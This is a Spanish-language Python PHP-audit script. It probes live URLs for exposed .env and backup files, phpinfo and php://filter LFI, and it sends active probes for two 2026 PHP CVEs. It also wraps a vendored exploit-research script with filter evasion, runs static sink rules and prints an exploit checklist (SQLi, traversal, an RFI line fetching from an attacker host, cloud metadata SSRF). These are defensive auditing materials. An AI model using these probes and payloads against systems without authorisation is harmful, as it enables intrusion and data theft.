#!/usr/bin/env python3
"""Auditoría PHP acotada: huella de versión, CVE-2026 del core, phpinfo
expuesto y LFI por wrapper php://filter, más el checklist clásico.

Fuentes (oct-2026):
  - CVE-2026-109618 (GHSA-w8hw-w9fx-j79w): la gestión de out-of-memory
    interrumpe PHP con datos internos de la petición a medio inicializar;
    la limpieza posterior los trata como válidos.
  - CVE-2026-109619 (GHSA-6wmf-4rv5-p3rp): estado interno de una petición
    sobrevive tras liberarse su memoria; la siguiente petición del mismo
    worker usa ese estado rancio antes de reinicializarse.
    Afectan a PHP 5.4–8.5.11 (CVSS 9.2, RCE sin autenticar + fuga de
    memoria). Parches: 8.5.12, 8.4.27, 8.3.36, 8.2.35. ≤8.1 es EOL y no
    recibe fix. (cloud.google.com blog 2026-10-21, php.net/archive/2026)
  - Clásicos: bugbase.ai top-10 (SQLi, XSS, RFI, LFI, CSRF, secuestro de
    sesión, traversal, IDOR, command injection, deserialización insegura),
    hacktricks PHP tricks (type juggling in_array/strcmp/preg_match, EAR,
    wrappers php://data://phar://, RCE vía eval/assert/usort/.htaccess/env,
    XAMPP CGI CVE-2024-4577), gist «List of PHP Exploitation Code»
    (exec/system/passthru/shell_exec/proc_open, eval/assert/create_function/
    preg_replace /e, callbacks ob_start/array_filter/usort, phpinfo() como
    divulgación) y netsolutions «severe PHP vulnerabilities».
"""

from i18n import t
import os
import argparse
import re
import secrets
import subprocess
import sys
import tempfile
import urllib.parse
from pathlib import Path

# versiones con fix de CVE-2026-109618/109619 por rama
PARCHES = {"8.5": (8, 5, 12), "8.4": (8, 4, 27), "8.3": (8, 3, 36),
           "8.2": (8, 2, 35)}
RUTA_FILTRO = ("php://filter/convert.base64-encode/resource=index.php")
PHPINFO_RUTAS = ("/phpinfo.php", "/info.php", "/pi.php", "/p.php",
                 "/test.php", "/php_information.php")
PARAMETROS_LFI = ("file", "page", "include", "path", "doc")
DESCARGO_RUTAS = ("/index.php~", "/index.php.bak", "/index.php.old",
                  "/.php.swp", "/phpunit.xml", "/composer.json", "/.env")
SONDEO_FUGA = 20  # peticiones por conexión para cazar estado rancio
VERSION = re.compile(r"PHP/?(\d+\.\d+(?:\.\d+)?)", re.I)


def _curl(url, segundos=10, cabeceras=False, cuerpo_a_devolver=4000):
    orden = ["curl", "-skL", "--max-time", str(segundos)]
    if cabeceras:
        orden += ["-D", "-", "-o", "/dev/null"]
    orden.append(url)
    try:
        proceso = subprocess.run(orden, capture_output=True, text=True,
                                 timeout=segundos + 5, check=False)
    except subprocess.TimeoutExpired:
        return ""
    return proceso.stdout[:cuerpo_a_devolver * 4]


def _version_de(texto):
    coincidencia = VERSION.search(texto)
    if not coincidencia:
        return None
    trozos = tuple(int(x) for x in coincidencia.group(1).split("."))
    if len(trozos) == 2:
        trozos += (0,)
    return trozos


def _veredicto_cve(version):
    if version is None:
        return ((t('php.veredicto_cve.unknown_version', 'no determinada')), (t('php.veredicto_cve.manual_check', 'comprobación manual: el servidor no publica versión de PHP')))
    rama = f"{version[0]}.{version[1]}"
    if rama in PARCHES:
        if version >= PARCHES[rama]:
            return (f"parcheado (rama {rama})",
                    (t('php.veredicto_cve.patched_advisory', 'CVE-2026-109618/109619 corregidos en esta rama')))
        return (f"VULNERABLE (rama {rama})",
                (t('php.veredicto_cve.upgrade_advice', 'actualiza a {value}.{detail}.{extra}: RCE sin autenticar + fuga de memoria', value=PARCHES[rama][0], detail=PARCHES[rama][1], extra=PARCHES[rama][2])))
    if version[0] == 8 or (version[0] == 7) or version >= (5, 4):
        return (f"VULNERABLE Y EOL (rama {rama})",
                (t('php.veredicto_cve.eol_advice', 'PHP ≤8.1 no recibe fix: migrar a 8.2+ es la única vía')))
    return ((t('php.veredicto_cve.old_version', 'anterior a 5.4 (rama {value})', value=rama)), (t('php.veredicto_cve.outside_advisory', 'fuera del rango publicado del advisory; trátalo como sin soporte')))



def _visible_verdict(verdict):
    if verdict.startswith('parcheado (rama '):
        branch = verdict[len('parcheado (rama '):-1]
        return t('php.verdict.patched', 'parcheado (rama {branch})', branch=branch)
    if verdict.startswith('VULNERABLE (rama '):
        branch = verdict[len('VULNERABLE (rama '):-1]
        return t('php.verdict.vulnerable', 'VULNERABLE (rama {branch})', branch=branch)
    if verdict.startswith('VULNERABLE Y EOL (rama '):
        branch = verdict[len('VULNERABLE Y EOL (rama '):-1]
        return t('php.verdict.eol', 'VULNERABLE Y EOL (rama {branch})', branch=branch)
    return verdict

def _sondeo_descargo(base, segundos):
    """Archivos que delatan o exponen una app PHP (backup de fuente,
    composer.json, .env). Se exige contenido característico: una página
    de error que reenvía a index.php no cuenta. Devuelve [(ruta, pista)]."""
    hallazgos = []
    for ruta in DESCARGO_RUTAS:
        cuerpo = _curl(base + ruta, segundos, cuerpo_a_devolver=2000)
        if not cuerpo:
            continue
        if "<?php" in cuerpo:
            hallazgos.append((ruta, (t('php.sondeo_descargo.source_exposed', 'código fuente al descubierto'))))
        elif ruta == "/composer.json" and ('"require"' in cuerpo
                                           or '"php"' in cuerpo):
            hallazgos.append((ruta, (t('php.sondeo_descargo.app_confirmed', 'app PHP confirmada'))))
        elif ruta == "/phpunit.xml" and "<phpunit" in cuerpo:
            hallazgos.append((ruta, (t('php.sondeo_descargo.development_exposed', 'entorno de desarrollo a la vista'))))
        elif ruta == "/.env" and re.search(
                r"^(?:[A-Z][A-Z0-9_]{2,})=\S", cuerpo, re.M):
            hallazgos.append((ruta, (t('php.sondeo_descargo.credentials_exposed', 'credenciales expuestas'))))
    return hallazgos


def _sondeo_fuga(raiz, segundos):
    """Sonda de caja negra del CVE-2026-109619 (estado rancio entre
    peticiones): marca una petición (ruta 404 que las páginas de error
    suelen reflejar) y hace 20 peticiones normales sobre la MISMA
    conexión; si la marca aparece más de una vez en las respuestas,
    datos de una petición anterior contaminaron a las siguientes.
    Devuelve True/False/None (None = sin reflejo, inconcluyente)."""
    marcador = "kit" + secrets.token_hex(6)
    primera = _curl(f"{raiz}/{marcador}.php", segundos)
    if marcador not in primera:
        return None  # el servidor no refleja la ruta: sonda sin señal
    orden = ["curl", "-sk", "--max-time", str(segundos), f"{raiz}/{marcador}.php"]
    for _ in range(SONDEO_FUGA):
        orden += ["--next", "-sk", "--max-time", str(segundos), f"{raiz}/"]
    try:
        proceso = subprocess.run(orden, capture_output=True, text=True,
                                 timeout=segundos * (SONDEO_FUGA + 1),
                                 check=False)
    except subprocess.TimeoutExpired:
        return None
    return proceso.stdout.count(marcador) > 1


def _sondeo_oom(url, segundos):
    """Sonda del CVE-2026-109618 (OOM a medio inicializar): POST de 16 MB
    para forzar la gestión de memoria y GET inmediato en la misma
    conexión. 5xx tras el POST = sospecha; 413 = el límite está en el
    servidor web, no en PHP (inconcluyente)."""
    cuerpo = Path(tempfile.mkstemp(prefix="kitoom")[1])
    try:
        cuerpo.write_bytes(b"A" * (16 * 1024 * 1024))
        orden = ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} ",
                 "--max-time", str(max(segundos, 30)), "-X", "POST",
                 "--data-binary", f"@{cuerpo}", url,
                 "--next", "-sk", "-o", "/dev/null", "-w", "%{http_code}",
                 "--max-time", str(segundos), url]
        try:
            proceso = subprocess.run(orden, capture_output=True, text=True,
                                     timeout=120, check=False)
        except subprocess.TimeoutExpired:
            return None
    finally:
        cuerpo.unlink(missing_ok=True)
    codigos = proceso.stdout.split()
    if len(codigos) != 2 or not all(c.isdigit() for c in codigos):
        return None
    post, get = (int(c) for c in codigos)
    if post == 413 or get == 413:
        return False
    return post >= 500 or get >= 500


def php_audit(url, segundos=10, seco=False, con_oom=True):
    parsed = urllib.parse.urlparse(url)
    if parsed.scheme not in {"http", "https"} or not parsed.netloc:
        raise ValueError((t('php.php_audit.invalid_url', '--url debe ser http(s)://host[/ruta]')))
    base = f"{parsed.scheme}://{parsed.netloc}"
    raiz = base + "/"
    if seco:
        print(('Plan: ' + t('php.php_audit.plan', '~{value} GETs + 1 POST de 16 MB acotados contra {detail}: huella de versión, descargas indiscretas (~/.bak/.old/composer.json/.env), phpinfo(), LFI php://filter, sonda de fuga entre peticiones (CVE-2026-109619)', value=4 + len(PHPINFO_RUTAS) + len(PARAMETROS_LFI) + SONDEO_FUGA, detail=base))
              + ((' ' + t('php.php_audit.oom_suffix', 'y sonda OOM (CVE-2026-109618)')) if con_oom
                 else (' ' + t('php.php_audit.no_oom_suffix', '(OOM omitido con --sin-oom)')))
              + (t('php.php_audit.checklist_suffix', '; el checklist va al final como referencia')))
        return 0
    hallazgos = 0
    cabeceras = _curl(url, segundos, cabeceras=True)
    version = _version_de(cabeceras)
    cuerpo = _curl(url, segundos)
    php_visible = bool(version) or "PHPSESSID" in cabeceras + cuerpo \
        or "phpinfo()" in cuerpo
    version_texto = ("%d.%d.%d" % version) if version else (t('php.php_audit.hidden_version', 'oculta'))
    print((t('php.php_audit.detection', 'PHP detectado: {value}; versión: {detail}', value=t('php.php_audit.yes', 'sí') if php_visible else t('php.php_audit.not_visible', 'no visible'), detail=version_texto)))
    if version:
        veredicto, consejo = _veredicto_cve(version)
        print(f"CVE-2026-109618/109619: {_visible_verdict(veredicto)} — {consejo}")
        if "parcheado" in veredicto:
            print((t('php.php_audit.additional_advisory', "CVE-2026-115560 (advisory 2026-10-23): INFORMATIVO — expuesto solo si la app cambia session.serialize_handler a 'php' con ini_set() en runtime antes de session_start() y session.upload_progress.enabled=1; no detectable sin acceso al código. Mitigación: session.upload_progress.enabled=0. Fix en el próximo bugfix release.")))
        if "VULNERABLE" in veredicto:
            hallazgos += 1
    else:
        print((t('php.php_audit.hidden_version_warning', 'CVE-2026-109618/109619: versión oculta — el rango 5.4–8.5.11 es casi todo PHP vivo, así que se JUZGA POR SONDES activas, no por la cabecera')))
    fugas = _sondeo_descargo(base, segundos)
    for ruta, pista in fugas:
        hallazgos += 1
        print((t('php.php_audit.disclosure', 'descarga indiscreta: {value} — {detail}', value=ruta, detail=pista)))
    if not fugas:
        print((t('php.php_audit.no_disclosures', 'descargas indiscretas: ninguna de las 7 rutas típicas respondió')))
    expuestos = []
    for ruta in PHPINFO_RUTAS:
        cuerpo = _curl(base + ruta, segundos)
        if "phpinfo()" in cuerpo or "PHP Extension" in cuerpo:
            expuestos.append(ruta)
    if expuestos:
        hallazgos += 1
        print((t('php.php_audit.phpinfo_exposed', 'phpinfo() expuesto en: {value} (divulgación de rutas, módulos y variables)', value=', '.join(expuestos))))
    else:
        print((t('php.php_audit.phpinfo_absent', 'phpinfo(): no expuesto en las rutas típicas')))
    lfi = []
    for parametro in PARAMETROS_LFI:
        prueba = _curl(f"{url}{'&' if '?' in url else '?'}{parametro}="
                       f"{urllib.parse.quote(RUTA_FILTRO, safe=':/=')}",
                       segundos)
        if re.search(r"PD9waHA|PC\?php", prueba):  # base64 de <?php
            lfi.append(parametro)
    if lfi:
        hallazgos += 1
        print((t('php.php_audit.lfi_probable', 'LFI probable vía php://filter en parámetro(s): {value} (respuesta con fuente base64)', value=', '.join(lfi))))
    else:
        print((t('php.php_audit.lfi_absent', 'php://filter: ningún parámetro típico devolvió fuente base64 (no descarta LFI en parámetros no comunes)')))
    fuga = _sondeo_fuga(raiz, segundos)
    if fuga is True:
        hallazgos += 1
        print((t('php.php_audit.cross_request_leak', 'FUGA entre peticiones: la marca de una petición apareció en respuestas posteriores — patrón compatible con CVE-2026-109619 (estado rancio); repite la prueba para confirmar antes de escalar')))
    elif fuga is False:
        print((t('php.php_audit.no_cross_request_leak', 'fuga entre peticiones: 20 peticiones en la misma conexión, sin contaminación de la marca')))
    else:
        print((t('php.php_audit.leak_inconclusive', 'fuga entre peticiones: INCONCLUYENTE (el servidor no refleja la ruta en el 404; prueba contra un endpoint que refleje parámetros)')))
    if con_oom:
        oom = _sondeo_oom(url, segundos)
        if oom is True:
            hallazgos += 1
            print((t('php.php_audit.oom_detected', 'OOM: POST de 16 MB seguido de GET devolvió 5xx en la misma conexión — patrón compatible con CVE-2026-109618; repite y confirma')))
        elif oom is False:
            print((t('php.php_audit.oom_absent', 'OOM: sin 5xx tras el POST de 16 MB (o el límite saltó en el servidor web: 413)')))
        else:
            print((t('php.php_audit.oom_inconclusive', 'OOM: INCONCLUYENTE (el POST no devolvió código)')))
    print()
    print(_checklist())
    return 0 if hallazgos else 1


CHECKLIST = """Checklist de exploits clásicos de PHP (guía, no automático):
 1. SQL injection — concatenar entrada en la query; probar admin' -- y
    inyección ciega por tiempo (SLEEP/BENCHMARK). [bugbase]
 2. XSS reflejado/storeado — entrada sin htmlspecialchars; contexto JS. [bugbase]
 3. RFI — include($_GET['p']) con allow_url_include=On: p=https://atacante/x.txt? [bugbase]
 4. LFI + wrappers — php://filter (leer fuente), data:// y expect:// (RCE
    si hay wrapper), phar:// contra unserialize implícita. [bugbase, hacktricks]
 5. Path traversal — ../../../../etc/passwd y filtros dobles (%252e). [bugbase]
 6. Type juggling — in_array('a', $nums, false), strcmp con array,
    '0e...' hashes con preg_match; comparaciones == vs ===. [hacktricks]
 7. Command injection — shell_exec/system/passthru con entrada en
    backticks o ;|&&. [bugbase, gist]
 8. Deserialización insegura — unserialize(user_data): POP chains con
    __wakeup/__destruct; phar:// como vector. [bugbase, hacktricks]
 9. Ejecución de código PHP — eval/assert/create_function/preg_replace /e,
    callbacks (ob_start, array_filter, usort) con cadena del atacante. [gist, hacktricks]
10. CSRF / secuestro de sesión / IDOR — tokens ausentes, PHPSESSID
    predecible o fijable, ids enumerables. [bugbase]
11. RCE por entorno/htaccess — RCE via env vars (cgi.force_redirect),
    .htaccess con auto_prepend_file, XAMPP CGI CVE-2024-4577 (%2d vs -). [hacktricks]
12. SSRF en funciones PHP — file_get_contents/curl con URL del usuario;
    metadatos 169.254.169.254; gopher:// (Gopherus). [bugbase]
13. CVE-2026-109618/109619 (core, CVSS 9.2) — RCE sin autenticar y fuga
    de memoria por estado de petición a medio inicializar/estado rancio;
    PHP 5.4–8.5.11; fix en 8.5.12/8.4.27/8.3.36/8.2.35; ≤8.1 EOL sin fix.
14. Divulgación — phpinfo() accesible, errores con ruta absoluta,
    get_defined_vars()/debug_backtrace en endpoints de depuración. [gist]
Referencias: bugbase.ai top-10 PHP · hacktricks PHP-tricks · gist
4d423134178730948f40abb70106b5bf · netsolutions severe-PHP ·
cloud.google.com CVE-2026-109618/109619 · php.net/archive/2026."""


def php_cve(url, activo=False, sink_scan=False, seco=False):
    """Delegar en el script de investigación Masriyan/php2shell (vendorizado
    en third_party/php2shell, MIT): huella de CMS/PHP, exposición de la
    config de session.upload_progress y verificación de la primitiva de
    envenenado del fichero de sesión (CVE-2026-109618/109619). passive =
    una sonda inerte; active = evasión de filtros + carrera, siempre sin
    ejecutar código en el objetivo."""
    parsed = urllib.parse.urlparse(url)
    if parsed.scheme not in {"http", "https"} or not parsed.netloc:
        raise ValueError((t('php.php_cve.invalid_url', '--url debe ser http(s)://host[/ruta]')))
    script = Path(__file__).resolve().parent / "third_party" / "php2shell" \
        / "php2shell.py"
    if not script.is_file():
        raise ValueError((t('php.php_cve.missing_vendor', 'falta {value} (vendorizado en el repo)', value=script)))
    orden = [sys.executable, str(script), "--url", url, "--no-confirm"]
    if activo:
        orden += ["--mode", "active"]
    if sink_scan:
        orden += ["--sink-scan"]
    if seco:
        print("Plan: " + " ".join(orden[2:]) +
              (' ' + t('php.php_cve.probe_description', '— sonda de la primitiva session.upload_progress (CVE-2026-109618/109619), sin ejecutar código en el objetivo; active añade evasión de filtros + carrera')))
        return 0
    try:
        proceso = subprocess.run(orden, timeout=300, check=False)
    except subprocess.TimeoutExpired:
        print((t('php.php_cve.probe_timeout', 'AVISO: php2shell no terminó en 300 s (objetivo lento o sonda active colgada por el WAF)')))
        return 3
    print()
    print(('[i] ' + t('php.php_cve.primitive_notice', 'PRIMITIVA_UPLOAD_PROGRESS se reporta arriba aparte del veredicto de versión: el parche cierra el bug de memoria, no la configuración; son dos hechos distintos.')))
    print(('[i] ' + t('php.php_cve.rce_reference', 'Explotación RCE documentada (repo sin LICENSE, no vendorizado): mefulton/CVE-2026-109618-analysis — poc/wp.py logró ejecución de comandos en PHP 8.4.7 + WordPress 7.1.3 (exact-build): OOM de CVE-2026-109618 divulga el layout y el estado rancio de CVE-2026-109619 ejecuta. https://github.com/mefulton/CVE-2026-109618-analysis')))
    return proceso.returncode


# reglas inspiradas en swisskyrepo/Vulny-Code-Static-Analysis,
# SrLiath/vuln-scan (MIT) y FeeiCN/Cobra (MIT), podadas a PHP puro y
# con severidades del criterio del kit
REGLAS_ESTATICO = (
    ("ALTA", "RCE: entrada de red en ejecutor de código",
     r"\b(eval|assert|create_function|preg_replace)\s*\([^)]*"
     r"\$_(GET|POST|REQUEST|COOKIE|FILES)"),
    ("ALTA", "RCE: entrada de red en función de comandos",
     r"\b(system|exec|passthru|shell_exec|popen|proc_open)\s*\([^)]*"
     r"\$_(GET|POST|REQUEST|COOKIE)"),
    ("ALTA", "RCE: backticks con variable",
     r"`[^`]*\$\w+[^`]*`"),
    ("ALTA", "LFI/RFI: include con entrada de red",
     r"\b(include|include_once|require|require_once)\s*\(?[^)]*"
     r"\$_(GET|POST|REQUEST|COOKIE)"),
    ("ALTA", "deserialización insegura de entrada de red",
     r"\bunserialize\s*\([^)]*\$_(GET|POST|REQUEST|COOKIE)"),
    ("ALTA", "callback de usuario con entrada de red",
     r"\b(call_user_func(_array)?|array_map|usort|array_filter|ob_start)"
     r"\s*\([^)]*\$_(GET|POST|REQUEST|COOKIE)"),
    ("MEDIA", "XSS reflejado: echo/print de entrada de red sin filtrar",
     r"\b(echo|print)\s+\$_(GET|POST|REQUEST|COOKIE)"
     r"(?!\s*;\s*//\s*xss-escapado)"),
    ("MEDIA", "SQLi: consulta con variable interpolada",
     r'''\b(mysql_query|mysqli_query|pg_query|query|exec)\s*\('''
     r'''[^)]*["'][^"']*\$\w+'''),
    ("MEDIA", "variable variable con entrada de red",
     r"\$\$\w+\s*=\s*.*\$_(GET|POST|REQUEST|COOKIE)"),
    ("MEDIA", "extract() sobre superglobal",
     r"\bextract\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)"),
    ("MEDIA", "operación de ficheros con entrada de red",
     r"\b(fopen|readfile|file_get_contents|file_put_contents|copy|rename"
     r"|unlink|chmod|move_uploaded_file)\s*\([^)]*\$_(GET|POST|REQUEST"
     r"|COOKIE|FILES)"),
    ("MEDIA", "comparación floja con == sobre entrada de red",
     r"\$_(GET|POST|REQUEST|COOKIE)[^\n]*[^=!<>]==[^=]"),
    ("BAJA", "API mysql_* deprecada (PHP 7+ la mató)",
     r"\bmysql_[a-z_]+\s*\("),
    ("BAJA", "in_array/array_search sin tercer argumento estricto",
     r"\bin_(array|array_search)\s*\([^)]*\$_(GET|POST|REQUEST)"
     r"[^)]*\)\s*(;|\))"),
    ("BAJA", "md5/sha1 como firma de datos no confiables",
     r"\b(md5|sha1)\s*\([^)]*\$_(GET|POST|REQUEST|COOKIE)"),
    ("BAJA", "error_reporting(E_ALL)/display_errors en posible producción",
     r'''\bini_set\s*\(\s*["']display_errors["']\s*,\s*["']?1'''),
)
IGNORAR_DIR = {"vendor", "node_modules", ".git", "min", "tests", "test"}



def _checklist():
    return t('php.checklist.content', "Checklist de exploits clásicos de PHP (guía, no automático):{newline} 1. SQL injection — concatenar entrada en la query; probar admin' -- y{newline}    inyección ciega por tiempo (SLEEP/BENCHMARK). [bugbase]{newline} 2. XSS reflejado/storeado — entrada sin htmlspecialchars; contexto JS. [bugbase]{newline} 3. RFI — include($_GET['p']) con allow_url_include=On: p=https://atacante/x.txt? [bugbase]{newline} 4. LFI + wrappers — php://filter (leer fuente), data:// y expect:// (RCE{newline}    si hay wrapper), phar:// contra unserialize implícita. [bugbase, hacktricks]{newline} 5. Path traversal — ../../../../etc/passwd y filtros dobles (%252e). [bugbase]{newline} 6. Type juggling — in_array('a', $nums, false), strcmp con array,{newline}    '0e...' hashes con preg_match; comparaciones == vs ===. [hacktricks]{newline} 7. Command injection — shell_exec/system/passthru con entrada en{newline}    backticks o ;|&&. [bugbase, gist]{newline} 8. Deserialización insegura — unserialize(user_data): POP chains con{newline}    __wakeup/__destruct; phar:// como vector. [bugbase, hacktricks]{newline} 9. Ejecución de código PHP — eval/assert/create_function/preg_replace /e,{newline}    callbacks (ob_start, array_filter, usort) con cadena del atacante. [gist, hacktricks]{newline}10. CSRF / secuestro de sesión / IDOR — tokens ausentes, PHPSESSID{newline}    predecible o fijable, ids enumerables. [bugbase]{newline}11. RCE por entorno/htaccess — RCE via env vars (cgi.force_redirect),{newline}    .htaccess con auto_prepend_file, XAMPP CGI CVE-2024-4577 (%2d vs -). [hacktricks]{newline}12. SSRF en funciones PHP — file_get_contents/curl con URL del usuario;{newline}    metadatos 169.254.169.254; gopher:// (Gopherus). [bugbase]{newline}13. CVE-2026-109618/109619 (core, CVSS 9.2) — RCE sin autenticar y fuga{newline}    de memoria por estado de petición a medio inicializar/estado rancio;{newline}    PHP 5.4–8.5.11; fix en 8.5.12/8.4.27/8.3.36/8.2.35; ≤8.1 EOL sin fix.{newline}14. Divulgación — phpinfo() accesible, errores con ruta absoluta,{newline}    get_defined_vars()/debug_backtrace en endpoints de depuración. [gist]{newline}Referencias: bugbase.ai top-10 PHP · hacktricks PHP-tricks · gist{newline}4d423134178730948f40abb70106b5bf · netsolutions severe-PHP ·{newline}cloud.google.com CVE-2026-109618/109619 · php.net/archive/2026.", newline='\n')


def _rule_title(title):
    if title == 'RCE: entrada de red en ejecutor de código':
        return t('php.rules.code_execution', 'RCE: entrada de red en ejecutor de código')
    if title == 'RCE: entrada de red en función de comandos':
        return t('php.rules.command_execution', 'RCE: entrada de red en función de comandos')
    if title == 'RCE: backticks con variable':
        return t('php.rules.backticks', 'RCE: backticks con variable')
    if title == 'LFI/RFI: include con entrada de red':
        return t('php.rules.file_inclusion', 'LFI/RFI: include con entrada de red')
    if title == 'deserialización insegura de entrada de red':
        return t('php.rules.deserialization', 'deserialización insegura de entrada de red')
    if title == 'callback de usuario con entrada de red':
        return t('php.rules.callback', 'callback de usuario con entrada de red')
    if title == 'XSS reflejado: echo/print de entrada de red sin filtrar':
        return t('php.rules.reflected_xss', 'XSS reflejado: echo/print de entrada de red sin filtrar')
    if title == 'SQLi: consulta con variable interpolada':
        return t('php.rules.sqli', 'SQLi: consulta con variable interpolada')
    if title == 'variable variable con entrada de red':
        return t('php.rules.variable_variable', 'variable variable con entrada de red')
    if title == 'extract() sobre superglobal':
        return t('php.rules.extract', 'extract() sobre superglobal')
    if title == 'operación de ficheros con entrada de red':
        return t('php.rules.file_operation', 'operación de ficheros con entrada de red')
    if title == 'comparación floja con == sobre entrada de red':
        return t('php.rules.loose_comparison', 'comparación floja con == sobre entrada de red')
    if title == 'API mysql_* deprecada (PHP 7+ la mató)':
        return t('php.rules.legacy_mysql', 'API mysql_* deprecada (PHP 7+ la mató)')
    if title == 'in_array/array_search sin tercer argumento estricto':
        return t('php.rules.loose_search', 'in_array/array_search sin tercer argumento estricto')
    if title == 'md5/sha1 como firma de datos no confiables':
        return t('php.rules.weak_signature', 'md5/sha1 como firma de datos no confiables')
    if title == 'error_reporting(E_ALL)/display_errors en posible producción':
        return t('php.rules.display_errors', 'error_reporting(E_ALL)/display_errors en posible producción')
    return title

def php_static(ruta, limite=400, seco=False):
    """Análisis estático de código PHP: catálogo de sumideros peligrosos
    con entrada de red, severidad ALTA/MEDIA/BAJA, salida fichero:línea.
    No sustituye a un auditor humano ni a Cobra; es la pasada rápida."""
    raiz = Path(ruta).expanduser()
    if not raiz.is_dir():
        raise ValueError((t('php.php_static.invalid_directory', "'{value}' no es un directorio; apunta a la raíz del código PHP", value=ruta)))
    ficheros = []
    for f in sorted(raiz.rglob("*.php")):
        if set(f.relative_to(raiz).parts) & IGNORAR_DIR:
            continue
        ficheros.append(f)
        if len(ficheros) >= limite:
            break
    if seco:
        print(('Plan: ' + t('php.php_static.plan', 'análisis estático de {value} .php bajo {detail} ({extra} reglas, sin ejecutar nada)', value=len(ficheros), detail=raiz, extra=len(REGLAS_ESTATICO))))
        return 0
    if not ficheros:
        print((t('php.php_static.no_files', 'sin ficheros .php bajo {value} (¿rutas a ignorar?)', value=raiz)))
        return 1
    hits = 0
    por_sev = {"ALTA": 0, "MEDIA": 0, "BAJA": 0}
    compiladas = tuple((sev, titulo, re.compile(patron))
                       for sev, titulo, patron in REGLAS_ESTATICO)
    for f in ficheros:
        try:
            lineas = f.read_text(errors="replace").splitlines()
        except OSError:
            continue
        for num, linea in enumerate(lineas, 1):
            if len(linea) > 600:  # minificado: fuera
                continue
            for sev, titulo, regex in compiladas:
                if regex.search(linea):
                    hits += 1
                    por_sev[sev] += 1
                    severidad = {
                        "ALTA": t('php.severity.high', 'ALTA'),
                        "MEDIA": t('php.severity.medium', 'MEDIA'),
                        "BAJA": t('php.severity.low', 'BAJA'),
                    }[sev]
                    print(f"{severidad} {f.relative_to(raiz)}:{num}: {_rule_title(titulo)}")
                    if os.environ.get("AUDITOR_MOSTRAR_SECRETOS") == "1":
                        print(f"      {linea.strip()[:120]}")
                    break
    print((t('php.php_static.summary', 'total: {value} avisos en {detail} ficheros (ALTA {extra}, MEDIA {context}, BAJA {item})', value=hits, detail=len(ficheros), extra=por_sev['ALTA'], context=por_sev['MEDIA'], item=por_sev['BAJA'])))
    return 0 if por_sev["ALTA"] else (1 if hits else 0)


def php_checklist(dry=False):
    if dry:
        print(('Plan: ' + t('php.php_checklist.plan', 'imprimir el checklist clásico de PHP (14 vectores, sin red)')))
        return 0
    print(_checklist())
    return 0


def main():
    parser = argparse.ArgumentParser(description=t('php.main.description', 'Auditoría PHP acotada: huella de versión, CVE-2026 del core, phpinfo{newline}expuesto y LFI por wrapper php://filter, más el checklist clásico.{newline}{newline}Fuentes (oct-2026):{newline}  - CVE-2026-109618 (GHSA-w8hw-w9fx-j79w): la gestión de out-of-memory{newline}    interrumpe PHP con datos internos de la petición a medio inicializar;{newline}    la limpieza posterior los trata como válidos.{newline}  - CVE-2026-109619 (GHSA-6wmf-4rv5-p3rp): estado interno de una petición{newline}    sobrevive tras liberarse su memoria; la siguiente petición del mismo{newline}    worker usa ese estado rancio antes de reinicializarse.{newline}    Afectan a PHP 5.4–8.5.11 (CVSS 9.2, RCE sin autenticar + fuga de{newline}    memoria). Parches: 8.5.12, 8.4.27, 8.3.36, 8.2.35. ≤8.1 es EOL y no{newline}    recibe fix. (cloud.google.com blog 2026-10-21, php.net/archive/2026){newline}  - Clásicos: bugbase.ai top-10 (SQLi, XSS, RFI, LFI, CSRF, secuestro de{newline}    sesión, traversal, IDOR, command injection, deserialización insegura),{newline}    hacktricks PHP tricks (type juggling in_array/strcmp/preg_match, EAR,{newline}    wrappers php://data://phar://, RCE vía eval/assert/usort/.htaccess/env,{newline}    XAMPP CGI CVE-2024-4577), gist «List of PHP Exploitation Code»{newline}    (exec/system/passthru/shell_exec/proc_open, eval/assert/create_function/{newline}    preg_replace /e, callbacks ob_start/array_filter/usort, phpinfo() como{newline}    divulgación) y netsolutions «severe PHP vulnerabilities».{newline}', newline='\n'))
    sub = parser.add_subparsers(dest="accion", required=True)
    audit = sub.add_parser("php-audit")
    audit.add_argument("--url", required=True)
    audit.add_argument("--segundos", type=int, default=10)
    audit.add_argument("--sin-oom", action="store_true",
                       help=(t('php.main.no_oom_help', 'omite la sonda OOM (POST de 16 MB)')))
    audit.add_argument("--dry-run", action="store_true")
    cve = sub.add_parser("php-cve")
    cve.add_argument("--url", required=True)
    cve.add_argument("--activo", action="store_true",
                     help=(t('php.main.active_help', 'modo active del vendor (evasión de filtros + carrera; sigue sin ejecutar código)')))
    cve.add_argument("--sink-scan", action="store_true",
                     help=(t('php.main.sink_help', 'buscar además sumideros include()/LFI')))
    cve.add_argument("--dry-run", action="store_true")
    estatico = sub.add_parser("php-static")
    estatico.add_argument("--ruta", required=True)
    estatico.add_argument("--limite", type=int, default=400,
                          help=(t('php.main.limit_help', 'máximo de ficheros .php (1-5000)')))
    estatico.add_argument("--dry-run", action="store_true")
    checklist = sub.add_parser("php-checklist")
    checklist.add_argument("--dry-run", action="store_true",
                           help=(t('php.main.dry_help', 'el checklist es estático: se imprime igual')))
    args = parser.parse_args()
    try:
        if args.accion == "php-cve":
            return php_cve(args.url, args.activo, args.sink_scan,
                           args.dry_run)
        if args.accion == "php-static":
            if not 1 <= args.limite <= 5000:
                parser.error((t('php.main.invalid_limit', '--limite fuera de 1..5000')))
            return php_static(args.ruta, args.limite, args.dry_run)
        if args.accion == "php-audit":
            return php_audit(args.url, args.segundos, args.dry_run,
                           not args.sin_oom)
        return php_checklist(args.dry_run)
    except (OSError, ValueError, subprocess.TimeoutExpired) as exc:
        parser.error(str(exc))


if __name__ == "__main__":
    raise SystemExit(main())
